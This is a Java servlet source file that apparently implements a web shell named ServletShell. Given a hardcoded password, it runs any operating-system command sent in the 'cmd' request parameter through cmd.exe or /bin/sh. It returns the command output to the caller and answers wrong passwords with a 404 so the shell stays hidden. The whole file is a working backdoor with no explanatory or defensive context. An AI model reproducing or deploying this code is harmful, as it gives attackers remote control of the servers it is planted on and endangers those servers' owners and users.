package org.sample.servlet;

import javax.servlet.ServletConfig;
import javax.servlet.ServletException;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.BufferedReader;
import java.io.InputStreamReader;

public class ServletShell extends HttpServlet {

    private static final String PASSWORD = "p@ssw0rd";

    @Override
    public void init(ServletConfig config) throws ServletException {
        super.init(config);
    }

    @Override
    protected void service(HttpServletRequest req, HttpServletResponse resp)
            throws ServletException, java.io.IOException {

        String cmd = req.getParameter("cmd");
        String pass = req.getParameter("pass");

        if (cmd == null || cmd.isEmpty()) {
            try {
                StringBuilder body = new StringBuilder();
                String line;
                BufferedReader reader = req.getReader();
                while ((line = reader.readLine()) != null) {
                    body.append(line);
                }
                String[] params = body.toString().split("&");
                for (String p : params) {
                    String[] kv = p.split("=", 2);
                    if (kv.length == 2) {
                        if ("pass".equals(kv[0])) pass = kv[1];
                        if ("cmd".equals(kv[0])) cmd = kv[1];
                    }
                }
            } catch (Exception ignored) {}
        }

        if (cmd == null || !PASSWORD.equals(pass)) {
            resp.sendError(404);
            return;
        }

        try {
            Process proc;
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                proc = Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", cmd});
            } else {
                proc = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
            }

            resp.setContentType("text/plain;charset=UTF-8");
            BufferedReader reader = new BufferedReader(
                    new InputStreamReader(proc.getInputStream(), "UTF-8"));
            String line;
            while ((line = reader.readLine()) != null) {
                resp.getWriter().println(line);
            }

            BufferedReader errReader = new BufferedReader(
                    new InputStreamReader(proc.getErrorStream(), "UTF-8"));
            while ((line = errReader.readLine()) != null) {
                resp.getWriter().println("[ERR] " + line);
            }

            proc.waitFor();
        } catch (Exception e) {
            resp.sendError(500);
        }
    }
}
